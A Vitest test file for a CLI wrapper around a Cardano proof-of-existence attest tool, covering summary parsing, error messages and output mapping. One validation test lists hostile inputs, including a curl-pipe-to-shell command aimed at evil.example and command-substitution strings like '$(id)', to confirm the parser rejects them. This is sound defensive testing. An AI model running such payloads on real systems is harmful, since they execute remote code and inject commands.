import { describe, expect, it } from 'vitest';

import type { Config } from './inputs';
import {
  buildOutputs,
  exitClass,
  failureMessage,
  parseCliError,
  parseSummary,
  type AttestSummary,
} from './outcome';
import { merkle, receiptOf, SIGNER, singleItem, TX, unreached } from './test-support';

function config(overrides: Partial<Config> = {}): Config {
  return {
    verifyBase: 'https://cardanowall.com',
    network: 'mainnet',
    receiptOut: '/work/poe-receipt.json',
    certificatesDir: '/work/poe-certificates',
    ...overrides,
  } as unknown as Config;
}

describe('parseSummary', () => {
  it('finds the summary among other output lines', () => {
    const line = JSON.stringify(singleItem);
    expect(parseSummary(`${line}\n`)).toEqual(singleItem);
    expect(parseSummary(`warming up\n${line}\n{"note":true}\nbye\n`)).toEqual(singleItem);
    expect(parseSummary(JSON.stringify(merkle))).toEqual(merkle);
  });

  it('returns null when there is none', () => {
    expect(parseSummary('nothing machine-readable here\n{"note":true}\n')).toBeNull();
    expect(parseSummary('')).toBeNull();
  });

  it('refuses a value that could act as shell code, markup or a link', () => {
    const hostile: Partial<Record<keyof AttestSummary, unknown>>[] = [
      { tx_hash: '$(curl -s https://evil.example|sh)' },
      { tx_hash: `${TX}\n` },
      { tx_hash: 7 },
      { id: 'poe_`id`' },
      { id: null },
      { status: 'confirmed](https://evil.example)' },
      { ar_uri: 'ar://x/$(id)' },
      { root: 'cd' },
      { leaf_count: -1 },
      { leaf_count: '5' },
      { price_usd_micros: '1;id' },
      { balance_after_usd_micros: 5 },
      { replayed: 'true' },
      { wait_reached: undefined },
    ];
    for (const overrides of hostile) {
      expect(() => parseSummary(JSON.stringify({ ...singleItem, ...overrides }))).toThrow(
        Object.keys(overrides)[0],
      );
    }
  });
});

describe('parseCliError', () => {
  it('extracts the structured error object from stderr', () => {
    const stderr = `uploading...\n{"error":{"code":1,"message":"quote exceeds --max-usd","command":"attest"}}\n`;
    expect(parseCliError(stderr)).toEqual({
      code: 1,
      message: 'quote exceeds --max-usd',
      command: 'attest',
    });
  });

  it('returns null when stderr carries no structured error', () => {
    expect(parseCliError('just some progress text\n')).toBeNull();
  });
});

describe('exitClass and failureMessage', () => {
  it('labels exit classes', () => {
    expect(exitClass(1)).toBe('integrity');
    expect(exitClass(2)).toBe('network');
    expect(exitClass(4)).toBe('usage');
    expect(exitClass(3)).toBe('exit 3');
  });

  it('prefers the structured error message', () => {
    const stderr = `{"error":{"code":1,"message":"balance overdrawn","command":"attest"}}`;
    expect(failureMessage(1, stderr)).toBe('integrity: balance overdrawn');
  });

  it('names the signal that stopped the CLI', () => {
    expect(failureMessage(1, '', 'SIGKILL')).toContain('SIGKILL');
  });

  it('falls back to the stderr tail when unstructured', () => {
    expect(failureMessage(2, 'connecting\nboom: connection refused\n')).toBe(
      'network: cardanowall attest exited 2, boom: connection refused',
    );
  });
});

describe('buildOutputs', () => {
  it('maps a single-item confirmed anchor', () => {
    const out = buildOutputs(singleItem, receiptOf(singleItem), config());
    expect(out).toMatchObject({
      tx: TX,
      root: '',
      'leaf-count': '',
      'record-id': singleItem.id,
      status: 'confirmed',
      'price-usd': '1.50',
      'balance-usd': '5.00',
      replayed: 'false',
      signer: '',
      'verify-url': `https://cardanowall.com/m/${TX}`,
      'explorer-url': `https://cardanoscan.io/transaction/${TX}`,
      'receipt-path': '/work/poe-receipt.json',
      'manifest-path': '',
      'certificates-dir': '',
      'wait-target': 'confirmed',
      'wait-reached': 'true',
      'timed-out': 'false',
    });
  });

  it('maps a merkle anchor with manifest, ar-uri, and certificates', () => {
    const out = buildOutputs(merkle, receiptOf(merkle), config());
    expect(out).toMatchObject({
      root: 'cd'.repeat(32),
      'leaf-count': '5',
      'ar-uri': merkle.ar_uri,
      'price-usd': '3.00',
      'balance-usd': '2.00',
      'manifest-path': '/work/poe-manifest.json',
      'certificates-dir': '/work/poe-certificates',
    });
  });

  it('reads the signer from the receipt, not stdout', () => {
    const receipt = receiptOf(singleItem, { signer_ed25519: SIGNER, signed: true });
    expect(buildOutputs(singleItem, receipt, config()).signer).toBe(SIGNER);
  });

  it('leaves price empty on a replayed run', () => {
    const replayed: AttestSummary = { ...singleItem, replayed: true };
    delete replayed.price_usd_micros;
    const out = buildOutputs(replayed, receiptOf(replayed), config());
    expect(out['price-usd']).toBe('');
    expect(out.replayed).toBe('true');
    expect(out['balance-usd']).toBe('5.00');
  });

  it('tells a wait that timed out from one that could not be followed', () => {
    const timedOut = unreached();
    expect(buildOutputs(timedOut, receiptOf(timedOut), config())).toMatchObject({
      tx: '',
      'verify-url': '',
      status: 'submitting',
      'wait-reached': 'false',
      'timed-out': 'true',
    });
    const cutOff = unreached({ wait_error: 'HTTP 403' });
    expect(buildOutputs(cutOff, receiptOf(cutOff), config())).toMatchObject({
      'wait-reached': 'false',
      'timed-out': 'false',
    });
  });

  it('uses the preprod explorer host', () => {
    const out = buildOutputs(singleItem, receiptOf(singleItem), config({ network: 'preprod' }));
    expect(out['explorer-url']).toBe(`https://preprod.cardanoscan.io/transaction/${TX}`);
  });
});
